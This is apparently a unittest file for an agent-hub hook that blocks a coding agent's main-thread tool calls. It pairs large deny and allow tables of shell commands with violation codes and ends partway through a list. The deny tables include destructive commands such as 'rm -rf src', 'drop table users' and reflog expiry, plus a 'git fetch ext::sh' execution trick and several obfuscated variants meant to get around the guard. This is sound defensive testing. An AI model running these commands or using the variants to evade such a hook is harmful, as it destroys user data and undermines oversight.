"""Tests for plugins/agent-hub/hooks/main_guard_rules.py: the main-thread habit guard (rules/core.md G06, G07).
Threat model: a model that drifts into old habits or makes an accident, never an adversary.
A tool call is allowed unless it matches a known violation category V1..V7; evasion tricks are NON_GOALS."""
import json
import os
import sys
import tempfile
import unittest
from pathlib import Path

REPO = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO / "plugins" / "agent-hub" / "hooks"))
import main_guard_rules as rules  # noqa: E402

CWD = "/work/repo"
LAM = "l\u00e0m tr\u1ef1c ti\u1ebfp"
PLAN_TEXT = "h\u00e3y l\u1eadp k\u1ebf ho\u1ea1ch"
SCRATCH = os.path.join(tempfile.gettempdir(), "brief.md")
PLAN = os.path.join(os.path.expanduser("~"), ".claude", "plans", "p.md")
MEMORY = os.path.join(os.path.expanduser("~"), ".claude", "projects", "proj", "memory", "note.md")


WRITES = [
    ('Write', 'src/x.ts', 'deny', 'V1'),
    ('Edit', 'plugins/agent-hub/rules/core.md', 'deny', 'V1'),
    ('MultiEdit', '/work/repo/a.py', 'deny', 'V1'),
    ('Write', '/work/repo/.cm-tmpx/a.md', 'deny', 'V1'),
    ('Write', '/etc/hosts', 'deny', 'V1'),
    ('Write', '', 'deny', 'V1'),
    ('Write', '/work/repo/.claude/projects/x/notmemory/a.md', 'deny', 'V1'),
    ('Write', '/var/folders/6m/_58jjm5x64b74qrnxxb2qx140000gn/T/brief.md', 'allow', 'ok'),
    ('Write', '/tmp/a.md', 'allow', 'ok'),
    ('Write', '.cm-tmp/batch/a.md', 'allow', 'ok'),
    ('Edit', '/work/repo/.cm-tmp/p1/rulings.md', 'allow', 'ok'),
    ('Write', PLAN, 'allow', 'ok'),
    ('Write', MEMORY, 'allow', 'ok'),
    ('Write', '/tmp/../work/repo/a.md', 'deny', 'V1'),
    ('Edit', 'openspec/changes/x/tasks.md', 'deny', 'V1'),
]

DENY = [
    ('echo hi > src/a.txt', 'V2'),
    ('cat a >> notes.md', 'V2'),
    ('echo x | tee src/a.txt', 'V2'),
    ('sed -i s/a/b/ src/a.txt', 'V2'),
    ("sed -i'' s/a/b/ f", 'V2'),
    ('git add -A', 'V3'),
    ('git commit -m x', 'V3'),
    ('git push origin main', 'V3'),
    ('git -C /work/repo commit -m x', 'V3'),
    ('git checkout -b topic', 'V3'),
    ('git branch topic', 'V3'),
    ('git stash', 'V3'),
    ('gh pr create --title x', 'V3'),
    ('gh pr merge 3', 'V3'),
    ('gh issue comment 4 -b x', 'V3'),
    ('rm -rf src', 'V2'),
    ('mv a b', 'V2'),
    ('cp a src/b', 'V2'),
    ('mkdir src/new', 'V2'),
    ('touch src/a', 'V2'),
    ("find . -name '*.pyc' -delete", 'V2'),
    ('find . -exec rm {} ;', 'V2'),
    ('ls && echo x > out.txt', 'V2'),
    ('echo $(echo a > src/z)', 'V2'),
    ('cat <<EOF > src/a.md\nbody\nEOF', 'V2'),
    ("python3 - <<E\nopen('rules/core.md','w').write('x')\nE", 'V6'),
    ('python3 -c "import os; os.remove(\'a\')"', 'V6'),
    ("perl -pi -e 's/a/b/' f", 'V2'),
    ('xargs rm < list', 'V2'),
    ('awk \'BEGIN{system("rm x")}\'', 'V6'),
    ('pytest -q', 'V5'),
    ('python3 -m unittest discover -s tests', 'V5'),
    ('python3 tools/check.py ruleset', 'V5'),
    ('npx vitest run', 'V5'),
    ('npm test', 'V5'),
    ('ruff check .', 'V5'),
    ('ls && pytest', 'V5'),
    ('npm run build', 'V5'),
    ('npm run lint', 'V5'),
    ('ssh host ls', 'V4'),
    ('git diff --output=src/a.patch', 'V2'),
    ('git log --output src/x', 'V2'),
    ('sort -o src/a src/a', 'V2'),
    ('sort -ro src/a f', 'V2'),
    ('sort --output=src/a f', 'V2'),
    ("sed -n 'w src/out' a", 'V2'),
    ("sed -e 's/a/b/w out' f", 'V2'),
    ("sed -n '1,/x/w out' f", 'V2'),
    ('sed e f', 'V2'),
    ("sed -e 's/x/y/e' f", 'V2'),
    ('echo x 1<>src/a', 'V2'),
    ('awk \'{print > "src/o"}\' f', 'V2'),
    ('awk \'{print | "sh"}\' f', 'V2'),
    ("gawk -i inplace '{print}' f", 'V2'),
    ('find . -fprint out', 'V2'),
    ('find . -fprint0 out', 'V2'),
    ('find . -execdir rm {} +', 'V2'),
    ('git commit -m x && git add a', 'V3'),
    ("sed -i '' -E 's/^- \\[ \\] 1.1 /- [x] 1.1 /' openspec/changes/x/tasks.md", 'V2'),
    ('if true; then git add -A; fi', 'V3'),
    ('docker rm x', 'V4'),
    ("docker exec db psql -c 'delete from t'", 'V4'),
    ("python3 - <<'E'\nimport os\nos.remove('x')\nE", 'V6'),
    ('python3 -c "open(\'a\',\'w\')"', 'V6'),
    ('python3 -c "print(__import__(\'os\'))"', 'V6'),
    ('curl -o out https://x', 'V2'),
    ('cp -t src a', 'V2'),
    ('cp a', 'V2'),
    ('S=src; echo y > $S/b', 'V2'),
    ('S=/tmp/x; S=src; touch $S/a', 'V2'),
    ('gh api -X POST repos/o/r/issues', 'V3'),
    ("printf 'ok' > src/w.txt; agent-hub stamp plan p1 --words src/w.txt", 'V2'),
    ("printf 'ok' > /tmp/claude-501/s/abc/scratchpad/w.txt; agent-hub check plan p1", 'V5'),
    ('agent-hub stamp plan p1 --words w.txt > openspec/changes/p1/tasks.md', 'V2'),
    ('xcrun simctl erase all', 'V4'),
    ('xcrun simctl install booted app.app', 'V4'),
    ('xcrun simctl delete all', 'V4'),
    ('xcrun devicectl device install app --device $D x.app', 'V4'),
    ('xcrun devicectl device process launch --device $D x', 'V4'),
    ('until grep -q done f; do rm f; done', 'V2'),
    ('until npm test; do sleep 5; done', 'V5'),
    ("perl -e 'alarm 5; exec @ARGV' bash -c 'until rm x; do sleep 1; done'", 'V2'),
    ("perl -e 'alarm 5; exec @ARGV' rm x", 'V2'),
    ("perl -e 'alarm 5; exec @ARGV' bash -c 'git commit -m x'", 'V3'),
    ('perl -e \'system("rm x")\'', 'V6'),
    ('perl -e \'alarm 5; exec @ARGV; system("rm x")\' bash -c \'sleep 1\'', 'V6'),
    ('docker exec shared-postgres psql -U postgres -d db -c "delete from users"', 'V4'),
    ('docker exec shared-postgres psql -U postgres -d db -c "select 1; drop table users"', 'V4'),
    ('docker exec shared-postgres psql -U postgres -d db -f mig.sql', 'V4'),
    ('docker exec shared-postgres sh -c \'psql -c "drop table x"\'', 'V4'),
    ('git reflog expire --expire=now --all', 'V3'),
    ('git reflog delete HEAD@{1}', 'V3'),
    ('git stash drop', 'V3'),
    ('git stash pop', 'V3'),
    ('git stash push -m x', 'V3'),
    ('git fetch origin && git merge origin/main', 'V3'),
    ('git pull origin main', 'V3'),
    ('git cherry-pick abc', 'V3'),
    ('git rev-list --all > src/x', 'V2'),
    ('find . -exec rm {} \\;', 'V2'),
    ('find . -exec mv {} /tmp/x \\;', 'V2'),
    ('find . -exec git commit -m x \\;', 'V3'),
    ('find . -exec sed -i s/a/b/ {} +', 'V2'),
    ('find . -type f -delete', 'V2'),
    ('find . -execdir ls {} \\;', 'V2'),
    ('find . -exec xargs rm {} \\;', 'V2'),
    ('awk \'{print $1 > "src/o"}\' f', 'V2'),
    ('awk \'{print "x" > "src/o"}\' f', 'V2'),
    ('awk \'{print "x" | "sh"}\' f', 'V2'),
    ('awk \'/"/{print > "src/o"}\' f', 'V2'),
    ('awk \'{print "a"; print > "src/o"}\' f', 'V2'),
    ('awk \'{printf "%s", $1 >> "src/o"}\' f', 'V2'),
    ("python3 - <<'E'\nopen('src/a.py', 'w').write('x')\nE", 'V6'),
    ("python3 - <<'E'\nimport sys\nopen(sys.argv[1], 'w').write('x')\nE", 'V6'),
    ("python3 - <<'E'\nopen('/tmp/claude-501/s/abc/scratchpad/a', mode='a').write('x')\nopen('src/b', 'wb').write(b'x')\nE", 'V6'),
    ("python3 - <<'E'\nopen('src/a', 'x')\nE", 'V6'),
    ("python3 - <<'E'\nopen('src/a', 'r+')\nE", 'V6'),
    ("python3 - <<'E'\nfrom pathlib import Path\nPath('src/a.txt').write_text('x')\nE", 'V6'),
    ("python3 - <<'E'\nfrom pathlib import Path\nPath('src/a.txt').write_bytes(b'x')\nE", 'V6'),
    ("python3 - <<'E'\nfrom pathlib import Path\nPath('src/a.txt').unlink()\nE", 'V6'),
    ("python3 - <<'E'\nimport os\nos.remove('src/a')\nE", 'V6'),
    ("python3 - <<'E'\nimport os\nos.rename('a', 'b')\nE", 'V6'),
    ("python3 - <<'E'\nimport os\nos.system('rm x')\nE", 'V6'),
    ("python3 - <<'E'\nimport subprocess\nsubprocess.run(['rm', 'x'])\nE", 'V6'),
    ('python3 - <<\'E\'\nimport json\nexec(\'open("src/a", "w")\')\nE', 'V6'),
    ("python3 - <<'E'\nimport json\nopen('/tmp/claude-501/s/abc/scratchpad/a', 'w').write('x')\nE\nrm src/a", 'V2'),
    ('python3 -c "open(\'src/a\', \'w\')"', 'V6'),
    ('python3 -m http.server 8765', 'V4'),
    ("cat > /tmp/claude-501/s/abc/scratchpad/gen.py <<'EOF'\nimport subprocess\nEOF\npython3 /tmp/claude-501/s/abc/scratchpad/gen.py", 'V7'),
    ("python3 - <<'E'\nimport json\nprint(json.load(open('a')))\nE\ngit add -A", 'V3'),
    ('node -e "require(\'fs\').writeFileSync(\'src/a.js\', \'x\')"', 'V6'),
    ('node -e "require(\'child_process\').execSync(\'rm x\')"', 'V6'),
    ('node -e "require(\'fs\').writeFileSync(process.argv[1], \'x\')" f', 'V6'),
    ('node -e "eval(\'1\')"', 'V6'),
    ('node -e "const f=require(\'fs\'); f.rmSync(\'a\')"', 'V6'),
    ('node -e "require(\'fs\').copyFileSync(\'a\', \'/tmp/claude-501/s/abc/scratchpad/b\')"', 'V6'),
    ('claude plugin install x', 'V4'),
    ('claude plugin uninstall x', 'V4'),
    ('claude plugin marketplace add x', 'V4'),
    ('npm install x', 'V4'),
    ('npm run probe', 'V5'),
    ('npm publish', 'V4'),
    ('npm view pkg --registry=x > src/a', 'V2'),
    ('env rm x', 'V2'),
    ('grep x a; npm test', 'V5'),
    ('pytest | sort', 'V5'),
    ('grep x log && npm run lint', 'V5'),
    ('echo x; npm run build', 'V5'),
    ('cat a | head; pytest -q', 'V5'),
    ('grep -c test_ x.log; python3 -m pytest', 'V5'),
    ("python3 - <<'E'\nimport os\nos.path.os.replace('src/a', 'src/b')\nE", 'V6'),
    ("python3 - <<'E'\nimport os\nos.path.os.execvp('rm', ['rm', 'src/a'])\nE", 'V6'),
    ("python3 - <<'E'\nimport os as o\no.replace('src/a', 'src/b')\nE", 'V6'),
    ("python3 - <<'E'\nimport shutil\nshutil.copy('a', 'src/b')\nE", 'V6'),
    ("cat <<'A'\nprint(1)\nA\npython3 - <<'B'\nimport os\nos.system('rm -rf src')\nB", 'V6'),
    ("python3 - <<'A'\nprint(1)\nA\npython3 - <<'B'\nimport os\nos.system('rm -rf src')\nB", 'V6'),
    ('/tmp/s/cat a', 'V7'),
    ('/tmp/x.sh --version', 'V7'),
    ('ln -s src/a /tmp/x', 'V2'),
    ('install -m 644 a /tmp/b', 'V2'),
    ('git fetch origin a:b', 'V3'),
    ('git fetch ext::sh', 'V3'),
    ("sed -n '\\|foo|w src/out' a", 'V2'),
    ("sed -n '/a/Iw src/out' a", 'V2'),
    ("sed -n '/a/,/b/w src/o' a", 'V2'),
    ("sed -n '1~2w src/o' a", 'V2'),
    ("sed '/x/!w src/o' a", 'V2'),
    ("sed -n '$w src/o' a", 'V2'),
    ("sed 's/a/b/w src/o' a", 'V2'),
    ("sed '1e id' a", 'V2'),
    ("sed -n '/a/M{w src/o\n}' a", 'V2'),
    ("sed 'r /etc/hosts' a", 'V2'),
    ("sed 'W src/o' a", 'V2'),
    ('docker exec db psql -c "select dblink_exec(\'x\', \'drop table t\')"', 'V4'),
    ('kubectl exec p -- ls', 'V4'),
    ('kubectl apply -f x.yaml', 'V4'),
    ('kubectl delete pod p', 'V4'),
    ('kubectl edit cm x', 'V4'),
    ('kubectl patch cm x -p y', 'V4'),
    ('kubectl scale --replicas=0 d/x', 'V4'),
    ('kubectl rollout restart d/x', 'V4'),
    ('kubectl cp p:/a b', 'V4'),
    ('kubectl port-forward p 80', 'V4'),
    ('kubectl run x --image y', 'V4'),
    ('kubectl create ns x', 'V4'),
    ('kubectl replace -f x', 'V4'),
    ('kubectl label pod p a=b', 'V4'),
    ('kubectl annotate pod p a=b', 'V4'),
    ('kubectl drain n', 'V4'),
    ('kubectl cordon n', 'V4'),
    ('kubectl taint nodes n a=b:NoSchedule', 'V4'),
    ('kubectl config use-context c', 'V4'),
    ('kubectl config set-context c', 'V4'),
    ('gh api -X POST repos/a/b', 'V3'),
    ('gh api -XPOST repos/a/b', 'V3'),
    ('gh api -XDELETE repos/a/b', 'V3'),
    ('gh api repos/a/b -f x=1', 'V3'),
    ('gh api repos/a/b --input f', 'V3'),
    ('gh api --method PUT x', 'V3'),
    ('gh api repos/a/b -X GET -X PATCH', 'V3'),
    ('gh repo create x', 'V3'),
    ('gh repo delete a/b', 'V3'),
    ('gh repo fork a/b', 'V3'),
    ('gh run rerun 5', 'V3'),
    ('gh run cancel 5', 'V3'),
    ('gh auth login', 'V3'),
    ('gh pr list --head $(git commit -m x) --json number', 'V3'),
    ('git tag v1', 'V3'),
    ('git tag -d v1', 'V3'),
    ('git tag -a v1 -m x', 'V3'),
    ('git tag -l -d v1', 'V3'),
    ('git config user.name x', 'V3'),
    ('git config --unset a', 'V3'),
    ('git config --global alias.x y', 'V3'),
    ('fvm install 3.0', 'V4'),
    ('fvm use 3', 'V4'),
    ('fvm remove x', 'V4'),
    ('find . | xargs rm', 'V2'),
    ('find . | xargs sed -i s/a/b/ ', 'V2'),
    ("find . | xargs sh -c 'rm x'", 'V2'),
    ('find . | xargs cat > src/a.txt', 'V2'),
    ('find . | xargs git commit', 'V3'),
    ('for f in a; do d=$(git commit -m x); done', 'V3'),
    ('curl -o src/a https://x', 'V2'),
    ('curl -O https://x', 'V2'),
    ('ls > src/a.txt', 'V2'),
    ('kubectl get pods > src/p.txt', 'V2'),
    ('cd /work/repo && echo a > out.txt', 'V2'),
    ('cd /tmp/x && cd /work/repo && echo a > out.txt', 'V2'),
    ('cd /tmp/x || cd /work/repo; echo a > out.txt', 'V2'),
    ('python3 -c "import html; open(\'src/a\', \'w\').write(\'x\')"', 'V6'),
    ('gh api repos/o/r/issues -Ftitle=x', 'V3'),
    ('gh api repos/o/r/issues --raw-field=title=x', 'V3'),
    ('gh api -XPOST repos/o/r/issues', 'V3'),
    ('gh api repos/o/r -fa=b', 'V3'),
    ('gh api repos/o/r --field a=b', 'V3'),
    ('gh api repos/o/r --input f.json', 'V3'),
    ('gh api repos/o/r --input=f.json', 'V3'),
    ('gh api repos/o/r --method POST', 'V3'),
    ('gh api repos/o/r --method=PUT', 'V3'),
    ('gh api repos/o/r -X DELETE', 'V3'),
    ('gh api graphql -F query=@q.graphql', 'V3'),
    ('echo x > $HOME/f', 'V2'),
    ('/tmp/x.sh --help', 'V7'),
    ('ls --help; rm x', 'V2'),
    ('curl -G -d x=y -o src/o https://e.x', 'V2'),
    ("python3 - <<'E'\nS = '/work/repo/'\nopen(S + 'o.txt', 'w').write('x')\nE", 'V6'),
    ("python3 - <<'E'\nS = '/tmp/x/'\nS += '../../work/repo/'\nopen(S + 'o', 'w')\nE", 'V6'),
    ("python3 - <<'E'\nS = '/tmp/x/'\nopen(S + '../../work/repo/o', 'w')\nE", 'V6'),
    ("python3 - <<'E'\nS = '/tmp/x/'\nS = '/work/repo/'\nopen(S + 'o', 'w')\nE", 'V6'),
    ("python3 - <<'E'\nimport sys\nopen(sys.argv[1] + 'o', 'w')\nE", 'V6'),
    ("python3 - <<'E'\nS = '/tmp/x/'\nopen(f'{T}o', 'w')\nE", 'V6'),
    ('docker volume rm v', 'V4'),
    ('docker network create n', 'V4'),
    ('docker run x', 'V4'),
    ('docker exec c sh', 'V4'),
    ('docker system prune', 'V4'),
    ('docker volume create v', 'V4'),
    ('defaults write a b 1', 'V4'),
    ('defaults delete a', 'V4'),
    ('screencapture -x src/s.png', 'V2'),
    ('screencapture -x', 'V2'),
]

ALLOW = [
    'git fetch',
    'git fetch origin',
    'git fetch --all -q',
    'git fetch --dry-run origin',
    'git fetch -v --quiet origin',
    'route get default',
    'agent-hub cache find x',
    "sed -n '/a/,/b/p' f",
    "sed -n 's/a/b/p' f",
    "sed -n '/a/Ip' f",
    "sed '1d;$d' f",
    "sed -n '\\|foo|p' a",
    "sed -e 's/a/b/' -e 'p' f",
    'npm view x version',
    'npm ls',
    'tree -L 2 -a',
    'docker exec db psql -c "select count(*) from t"',
    'cat a',
    'rg foo src',
    'git log --oneline -3',
    "python3 - <<'E'\nimport os\nprint(os.path.join('a', 'b'), os.getcwd())\nE",
    "python3 - <<'E'\nprint('a'.replace('a', 'b'))\nE",
    "python3 - <<'E'\nimport json\nprint(json.dumps({'a': 1}))\nE",
    "python3 - <<'E'\nimport os\nprint(os.environ.get('HOME'))\nE",
    'node -e \'const fs=require("fs"); console.log(fs.readFileSync("a","utf8"))\'',
    'node -e \'const j=JSON.parse("{}"); console.log(j["a"], process.argv[2])\'',
    "cat <<'A'\nprint(1)\nA\npython3 -c 'print(2)'",
    'kubectl config view --minify',
    'kubectl config get-contexts',
    'kubectl config current-context',
    'kubectl --context c get ns --request-timeout=15s',
    'kubectl -n x describe pod p',
    'kubectl logs p -n x --tail 20',
    'kubectl top nodes',
    'kubectl get pods -o yaml',
    'gh pr list --repo a/b',
    'gh pr view 3',
    'gh pr checks 3 --repo a/b 2>&1 | head -3',
    'gh pr diff 3',
    'gh pr status',
    'gh issue list',
    'gh issue view 4',
    'gh repo list --limit 5',
    'gh repo view a/b',
    'gh run list',
    'gh run view 5',
    'gh auth status',
    'gh api -X GET repos/a/b',
    'gh api repos/a/b/contents/x -q .content | base64 -d',
    'gh api repos/a/b --jq .name | jq .',
    'gh pr list -R a/b --head $(git branch --show-current) --json number,url 2>&1 | head -3',
    'git tag --list',
    "git tag -l 'v*'",
    'git check-ignore -v a b',
    'git config --get user.name',
    'git config -l',
    'git config --list',
    'fvm list',
    'flutter --version',
    'dart --version',
    'fvm flutter --version',
    'find . -type f | xargs wc -l | sort -n | tail',
    "find . -name '*.md' | xargs ls -l",
    'find . | xargs -0 ls -la',
    'find . | xargs -n 1 head -3',
    'for p in a b; do set -- $p; echo $2; done',
    'for d in a b; do x=$(dirname "$d"); [ -f "$x/y" ] || echo MISS; done',
    'qlmanage -t -s 900 -o /tmp/x a.pdf',
    'cd /tmp/x && qlmanage -t -o /tmp/x a.pdf',
    'scutil --dns',
    'scutil --proxy | head',
    'nettop -l1',
    'nettop -P -L 1 -J bytes_in,bytes_out',
    'dig example.com',
    'nslookup example.com',
    'host example.com',
    "curl -o /dev/null -w '%{http_code}\\n' https://x",
    'curl -s -o /tmp/x/a.html https://x',
    "curl -sIL -o /dev/null -w '%{url_effective}' https://x",
    'curl -s --compressed -m 60 -o /tmp/p.json https://x',
    'kubectl get pods > /tmp/a.txt',
    'git log --oneline > /tmp/a.txt 2>&1',
    'gh pr list >> .cm-tmp/p.txt',
    'cd /tmp/x && echo a > /tmp/x/out.txt',
    'cd /tmp/x 2>/dev/null || cd /tmp; echo a > /tmp/out.txt',
    'python3 -I -c "import html; print(html.unescape(\'&amp;\'))"',
    'python3 -c "import unicodedata; print(unicodedata.normalize(\'NFC\', \'a\'))"',
    'echo aGk= | base64 -d',
    'grep -E error be_lint.log | sort | head',
    'comm -12 lint_files.txt mine.txt',
    'wc -l < lint.log',
    'diff test_a.log test_b.log',
    'cat build.log | grep FAIL',
    'echo npm test',
    'git status',
    'git -C /work/repo status',
    'git -C . status',
    'git log --oneline -5 | xargs echo',
    'git ls-files | xargs wc -l',
    'ls | xargs -n1 basename',
    'kubectl get pods -n web',
    'kubectl -n web get pods -o json',
    'kubectl --context prod get svc',
    'kubectl logs p --tail 50',
    'gh api repos/o/r/pulls',
    'gh api -X GET repos/o/r',
    'gh api -XGET repos/o/r',
    'curl -sS https://e.x',
    'curl -s http://localhost:20128/v1/models',
    "cat <<'A'\nimport os\nos.system('x')\nA\npython3 - <<'B'\nprint(1)\nB",
    'rg foo src | head',
    'rg -n -i foo',
    'file a.png',
    'S=/tmp/x; echo hi > $S/f',
    'cd /tmp/x; ls',
    'echo x > /tmp/y',
    'ls --help',
    'rg --help',
    'gh --help',
    'agent-hub --help',
    'agent-hub --help | head -30',
    'agent-hub check plan --help',
    'docker --help',
    'kubectl --help',
    'ls --version',
    'jq -V',
    'set -a; . ~/.config/agent-hub/.env; set +a',
    'set -a; . ~/.config/agent-hub/.env 2>/dev/null; set +a; echo hi',
    'set -a; source .env.local; set +a',
    'set -a; . ./.env; set +a',
    "curl -sS -m 15 -o /tmp/n.json -G https://e.x/v1 --data-urlencode 'input=abc' -d v2=true",
    'curl -s -o /tmp/b.json https://e.x',
    "python3 - <<'E'\nS = '/tmp/claude-501/s/abc/scratchpad/'\nopen(S + 'o.txt', 'w').write('x')\nE",
    "python3 - <<'E'\nS = '/tmp/claude-501/s/abc/scratchpad'\nopen(f'{S}/o.txt', 'w').write('x')\nE",
    'xcrun simctl runtime list',
    'xcrun simctl runtime list -v',
    'xcrun simctl spawn booted launchctl list',
    'xcrun xctrace list devices',
    'xcrun devicectl list devices',
    'xcrun simctl list devices',
    'xcrun simctl io booted screenshot /tmp/s.png',
    "sqlite3 'file:/x/y.db?mode=ro' 'select 1'",
    "sqlite3 -readonly /x/y.db 'select count(*) from t'",
    'docker context ls',
    'docker volume ls',
    'docker network ls',
    'docker images',
    'docker info',
    'docker version',
    'docker stats --no-stream',
    'docker ps -a --format x',
    'docker logs c --tail 5',
    'docker inspect c',
    'docker image ls',
    'docker container ls',
    'pg_isready -h localhost -p 5432',
    'defaults read com.apple.finder',
    'defaults read /Applications/x.app/Contents/Info CFBundleIdentifier',
    'screencapture -x /tmp/s.png',
    'screencapture -x -R609,44,402,851 /tmp/w.png',
    'caffeinate -t 5',
    'caffeinate -u -t 2',
    'git status --porcelain',
    'git log --oneline -5',
    'git diff HEAD',
    'git -C /work/repo diff --stat',
    'git show HEAD:a',
    'git rev-parse HEAD',
    'git branch --show-current',
    'git ls-files | head',
    'ls -la',
    'cat a | head -5',
    'rg foo src | wc -l',
    'grep -rn x . 2>&1 | head',
    'head -5 a; tail -3 b',
    'sed -n 1,5p a',
    "find . -name '*.md'",
    'jq . a.json',
    'pwd',
    'cd src && ls',
    'echo done',
    'ls > /dev/null 2>&1',
    'rg pytest docs',
    "echo 'git commit' is text",
    'gh pr checks 3',
    'gh run view 9',
    'agent-hub stamp plan p1 --words ok',
    'agent-hub store match --files a',
    'agent-hub env-approve x',
    'openspec archive p1',
    'openspec list',
    'echo x > /tmp/a.txt',
    'echo x > .cm-tmp/p1/rulings.md',
    'cat a | tee /tmp/b > /dev/null',
    'mkdir -p .cm-tmp/p1',
    'rm -f /tmp/a.txt',
    'docker ps',
    "docker ps -a --format '{{.Names}}'",
    'docker logs --tail 50 web',
    'docker inspect web',
    "docker exec db psql -U u -d d -At -c 'select count(*) from t'",
    'docker exec -it db psql -Atc "select 1" postgres://h/db',
    'psql -At -c "with x as (select 1) select * from x" db',
    'git merge-base HEAD main',
    'git remote -v',
    'git remote',
    'git stash list',
    'git stash show -p',
    'git worktree list',
    'git log --oneline | sort | uniq -c',
    'for f in a b; do echo $f; done',
    'while read l; do echo $l; done < a',
    'if [ -f a ]; then echo y; fi',
    'for f in $(ls); do cat $f | wc -l; done',
    'cp src/a /tmp/a',
    'cp -r src/a .cm-tmp/x',
    'du -sh .',
    'pgrep -fl node',
    'lsof -i :3000',
    'ps aux | head',
    'node --version',
    'python3 --version',
    'command -v git',
    'curl -s https://example.com',
    "curl -sS -m 5 -H 'A: b' https://x/y",
    'curl -sI -X GET https://x',
    'python3 -c "import json,sys; print(json.load(sys.stdin))"',
    "python3 - <<'E'\nimport json\nprint(json.dumps({}))\nE",
    'python3 -I -c "print(open(\'f\').read())"',
    'jq -r .a f.json',
    'sort -u a',
    'uniq -c a',
    'tree -L 2',
    "awk '{print $1}' f",
    'awk -F: \'$1=="a" {print $2}\' f',
    "sed -E 's/x/y/g' f",
    "sed -n '/web/p' f",
    "sed -n '1,5p;$p' f",
    'git log @{u}..HEAD --oneline',
    'S=/tmp/x; mkdir -p $S/a; echo y > $S/a/b',
    'gh issue status',
    "cd /work/repo && W=/tmp/claude-501/s/abc/scratchpad/w.txt && printf 'ok\\n' > $W && agent-hub stamp plan openspec/changes/x --words $W 2>&1 | tail -1",
    "printf 'ok' > /tmp/claude-501/s/abc/scratchpad/w.txt; OPENSPEC_TELEMETRY=0 agent-hub stamp plan p1 --words /tmp/claude-501/s/abc/scratchpad/w.txt",
    'xcrun simctl io booted screenshot /tmp/claude-501/s/abc/scratchpad/a.png 2>&1 | tail -1',
    'xcrun simctl spawn $S log show --last 2m --style compact 2>/dev/null | grep -i error | head -12',
    'xcrun simctl listapps booted | grep -c app',
    "xcrun devicectl device info files --device $D --domain-type systemCrashLogs 2>&1 | grep -E '^Runner' | tail -2",
    'xcrun devicectl device copy from --device $D --domain-type systemCrashLogs --source a.ips --destination /tmp/claude-501/s/abc/scratchpad/crash/a.ips',
    'C=/tmp/claude-501/s/abc/scratchpad/crash; xcrun devicectl device copy from --device $D --source a.ips --destination $C/$f',
    "sleep 25; grep -E 'a|b' /tmp/claude-501/s/abc/scratchpad/run.log | tail -8; tail -c 100 /tmp/claude-501/s/abc/scratchpad/run.log",
    'until grep -q done /tmp/claude-501/s/abc/scratchpad/run.log; do sleep 5; done',
    'perl -e \'alarm 570; exec @ARGV\' bash -c "until grep -qE \'Error|done\' /tmp/claude-501/s/abc/scratchpad/r.log || ! pgrep -f snapshot >/dev/null; do sleep 8; done"; tail -c 1500 /tmp/claude-501/s/abc/scratchpad/r.log',
    'perl -e \'alarm 580; exec @ARGV\' bash -c \'while pgrep -f "flutter_tools" >/dev/null; do sleep 10; done\'',
    'docker exec -i shared-postgres psql -U postgres -d db -c "select id from users limit 3"',
    "docker exec shared-postgres psql -U postgres -At -c 'select 1'",
    'git fetch origin main -q; git merge-tree --write-tree --name-only HEAD origin/main 2>&1 | head -20',
    'git reflog -8 --date=iso | cat; git stash show --stat stash@{0} | tail -45; git stash list',
    'git rev-list --count HEAD..origin/main; git describe --tags; git cherry -v origin/main; git ls-remote origin main',
    "find public -type f -size +300k -exec ls -lh {} \\; | awk '{print $5,$9}' | head -8",
    "find . -name '*.md' -exec grep -l TODO {} + | head",
    "find ~/Code \\( -name 'errors.yaml' -o -name 'review.md' \\) -not -path '*/node_modules/*' 2>/dev/null | head -30",
    'awk \'/^## Wave/{w=$0} /Files:/{print w" | "substr($0,1,170)}\' tasks.md | head -20',
    'awk \'{print "a>b", $1}\' f',
    'awk \'$1 ~ /x/ {print "| " $2}\' f',
    "python3 - <<'E'\nimport json\nj = json.load(open('drizzle/meta/_journal.json'))\nopen('/tmp/claude-501/s/abc/scratchpad/o.txt', 'w').write('\\n'.join(j))\nE",
    'python3 -c "import json; open(\'/tmp/claude-501/s/abc/scratchpad/o.json\', \'w\').write(json.dumps({\'a\': 1}))"',
    "python3 - <<'E'\nimport json, glob\nfor p in sorted(glob.glob('/tmp/claude-501/s/abc/scratchpad/crash/*.ips')):\n    print(json.load(open(p)).keys())\nE",
    "python3 - <<'E'\nfrom pathlib import Path\nPath('/tmp/claude-501/s/abc/scratchpad/a.txt').write_text('x')\nE",
    "node - <<'E'\nconst fs = require('fs');\nfs.writeFileSync('/tmp/claude-501/s/abc/scratchpad/o.txt', 'x');\nE",
    'node -e "require(\'fs\').writeFileSync(\'/tmp/claude-501/s/abc/scratchpad/o.txt\', \'x\')"',
    'node -e "console.log(JSON.parse(require(\'fs\').readFileSync(\'package.json\', \'utf8\')).name)"',
    'claude plugin list 2>&1 | grep -A3 -i agent-hub | head -40; claude plugin marketplace list 2>&1 | grep agent-hub',
    'npm view @scope/pkg license version 2>&1 | head -12',
    'npm ls --depth=0',
    'npm list',
    'tsc --version',
    'traceroute -n -w 2 -q 2 -m 8 8.8.8.8 2>&1 | head -12',
    'ping -c 6 -q 1.1.1.1 2>&1 | tail -2',
    'netstat -I en0 -d | head -3',
    'ipconfig getifaddr en0',
    '(lsof -nP -iTCP:3000 -sTCP:LISTEN | head -2)',
    'uptime',
    'mdfind -name x | head',
    'env',
    'env | grep -i path',
    'ifconfig en0',
]

HISTORY_DENY = [
    ('sed -i \'\' -E \'s/^- \\[ \\] 6\\.2 /- [x] 6.2 /\' feat-x-categories-home-mode/tasks.md && echo cat $(grep -c "^- \\[x\\]" feat-x-categories-home-mode/tasks.md); awk \'/^- \\[ \\] 7\\.1/{p=1} p{print substr($0,1,700)}\' feat-x-categories-home-mode/tasks.md | head -12', 'V2'),
    ('cd /tmp/s/050110168482/scratchpad/wt-backend && git push -u origin feat/feat-x-kho-do 2>&1 | head -6; gh repo view orgx/appx-backend --json viewerPermission -q .viewerPermission 2>&1 | head -2', 'V3'),
    ("export PATH=/srv/u/fvm/versions/3.41.9/bin:$PATH; flutter pub get --offline 2>&1 | tail -6; git -C .. diff HEAD --stat -- '*/pubspec.yaml' | tail -5", 'V4'),
    ('cd /srv/u/Code/appx/appx-backend && B=/srv/u/Code/_infra/postgres/bin/task-db.sh; go vet ./... ; echo "vet=$?"; TEST_DATABASE_URL="$(bash $B url appx featx-migrate)" go test -p 1 -count=1 ./internal/migration/ 2>&1 | tail -2; export TEST_DATABASE_URL="$(bash $B url appx featx)"; go test -p 1 -count=1 $(go list ./... | grep -v internal/migration) 2>&1 | grep -v "INFO http" | g', 'V5'),
